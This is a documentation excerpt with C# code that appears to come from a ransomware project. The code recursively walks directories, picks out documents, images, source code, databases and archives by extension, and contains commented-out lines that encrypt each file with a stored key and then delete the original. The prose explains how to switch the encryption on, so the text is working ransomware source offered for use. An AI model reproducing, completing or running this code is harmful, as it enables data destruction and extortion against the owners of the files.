This method is responsible for getting all files in a Directory and Sub-Directories. For each Directory it will try to get all the files from the current directory, and then checks if the file's extension is one of the extensions defined in `validExtensions`. All extension types have to be lowercase, since this method will set the file's extension to lowercase when checking.

`skipPath` is basically the same as the `validExtensions` array, but used to skip certain paths for faster results. When testing this feature didn't work, but it didn't crash eighter. This will be investigated. 

Encryption is disabled for testing purposes but you can uncomment the line `//Crypto.FileEncrypt(s, Properties.Settings.Default.key);` to also encrypt files the application has found.
```csharp
string[] file;
        private void ShowAllFoldersUnder(string path, int indent)
        {
            try
            {
                if ((File.GetAttributes(path) & FileAttributes.ReparsePoint)
                    != FileAttributes.ReparsePoint)
                {
                    foreach (string folder in Directory.GetDirectories(path))
                    {
                        if (!folder.Contains("System Volume Information"))
                        {
                            try
                            {
                                file = Directory.GetFiles(Path.GetFullPath(folder));
                            }
                            catch (Exception ex) { write(ex.Message); }

                            foreach (string s in file)
                            {
                                string ext = Path.GetExtension(s);
                                var validExtensions = new[]
                                {
                                ".jpg", ".jpeg", ".gif", ".mp3", ".m4a", ".wav", ".pdf", ".raw", ".bat", ".json", ".doc", ".txt", ".png", ".cs", ".c", ".java", ".h", ".rar", ".zip", ".7zip",
                                ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".odt", ".csv", ".sql", ".mdb", ".sln", ".php", ".asp", ".aspx", ".html", ".xml", ".psd", ".xhtml", ".odt", ".ods", ".wma",
                                ".wav", ".mpa", ".ogg", ".arj", ".deb", ".pkg", ".rar", ".tar.gz", ".gz", ".zip", ".py", ".pl", ".bin", ".ai" ,".ico",
                                ".asp", ".aspx", ".css", ".js", ".py", ".sh", ".vb", "java", ".cpp"
                            };

                                // "skipPath" is experimental and currently not working
                                var skipPath = new[]
                                {
                                "System32", "WinSxS", "Program Files"
                            };

                                if (validExtensions.Contains(ext.ToLower()))
                                {
                                    //Task.Run(() => Crypto.FileEncrypt(s, Properties.Settings.Default.key));

                                    try
                                    {
                                        //File.Delete(s);
                                    }
                                    catch (Exception ex2)
                                    {
                                        write("Cant delete file " + ex2.Message);
                                        Log(ex2.Message, "ShowAllFoldersUnder > Delete Error");
                                    }

                                    write("Encrypted " + s);
                                }

                            }
                        }

                        ShowAllFoldersUnder(folder, indent + 2);
                    }
                }
            }
            catch (Exception e) { write(e.Message); Log(e.Message, "ShowAllFolderUnder > General Error"); }
            
        }
```